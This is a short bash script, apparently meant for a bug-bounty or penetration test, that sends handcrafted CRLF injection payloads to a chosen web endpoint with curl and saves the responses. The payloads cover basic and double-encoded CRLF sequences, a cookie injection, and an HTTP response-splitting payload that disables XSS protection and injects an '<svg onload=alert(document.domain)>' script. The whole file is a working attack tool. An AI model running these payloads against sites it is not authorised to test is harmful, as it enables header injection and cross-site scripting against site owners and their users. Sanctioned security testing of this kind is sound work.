#!/bin/bash
#
# manual_crlf_test.sh
#
# Manual CRLF Injection Testing - 100% Manual, No Scanners
# Tests CRLF injection using curl
#
# Usage:
#   ./manual_crlf_test.sh <BASE_URL> <endpoint> <param>
#   ./manual_crlf_test.sh http://target.com /redirect url
#
# Compliance: Manual testing only - uses curl, no automated scanners

set -e

BASE_URL="$1"
ENDPOINT="$2"
PARAM="$3"
EMAIL="${EMAIL:-test@example.com}"

if [ -z "$BASE_URL" ] || [ -z "$ENDPOINT" ] || [ -z "$PARAM" ]; then
    echo "Usage: $0 <BASE_URL> <endpoint> <param>"
    echo "Example: $0 http://target.com /redirect url"
    exit 1
fi

TIMESTAMP=$(date +%Y%m%d_%H%M%S)
RESULTS_DIR="crlf_injection_results_${TIMESTAMP}"
mkdir -p "$RESULTS_DIR"

echo "============================================================"
echo "Manual CRLF Injection Testing"
echo "============================================================"
echo "Target: $BASE_URL"
echo "Endpoint: $ENDPOINT"
echo "Parameter: $PARAM"
echo ""
echo "[*] MANUAL TESTING - No automated scanners"
echo "    Using curl with handcrafted payloads"
echo ""

# Basic CRLF payloads
echo "[*] Testing basic CRLF injection..."
CRLF_PAYLOADS=(
    "%0dSet-Cookie:csrf_token=test;"
    "%0d%0aheader:header"
    "%0aheader:header"
    "%0dheader:header"
)

for payload in "${CRLF_PAYLOADS[@]}"; do
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${payload}"
    
    echo "  → Testing: $payload"
    curl -k -s -v -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualCRLFTest/1.0" \
        -H "X-Candidate-Email: $EMAIL" \
        "$url" > "${RESULTS_DIR}/basic_$(date +%s).txt" 2>&1 || true
    sleep 1
done

# Encoded CRLF payloads
echo ""
echo "[*] Testing encoded CRLF injection..."
ENCODED_PAYLOADS=(
    "/%250aheader:header"
    "/%25250aheader:header"
    "/%25%30aheader:header"
)

for payload in "${ENCODED_PAYLOADS[@]}"; do
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${payload}"
    
    echo "  → Testing: $payload"
    curl -k -s -v -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualCRLFTest/1.0" \
        -H "X-Candidate-Email: $EMAIL" \
        "$url" > "${RESULTS_DIR}/encoded_$(date +%s).txt" 2>&1 || true
    sleep 1
done

# CRLF to XSS
echo ""
echo "[*] Testing CRLF to XSS..."
CRLF_XSS="%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23%0d%0a<svg%20onload=alert(document.domain)>%0d%0a0%0d%0a/%2e%2e"

url="${BASE_URL}${ENDPOINT}?${PARAM}=${CRLF_XSS}"
echo "  → Testing CRLF to XSS payload"
curl -k -s -v -w "\nHTTP_CODE:%{http_code}\n" \
    -H "User-Agent: ManualCRLFTest/1.0" \
    -H "X-Candidate-Email: $EMAIL" \
    "$url" > "${RESULTS_DIR}/crlf_xss_$(date +%s).txt" 2>&1 || true

echo ""
echo "[*] Manual testing complete"
echo "[*] Results saved to: $RESULTS_DIR"
echo ""
echo "Next steps:"
echo "  1. Manually review each response (use -v flag output)"
echo "  2. Check response headers for injected headers"
echo "  3. Check for response splitting indicators"
echo "  4. Document findings manually"



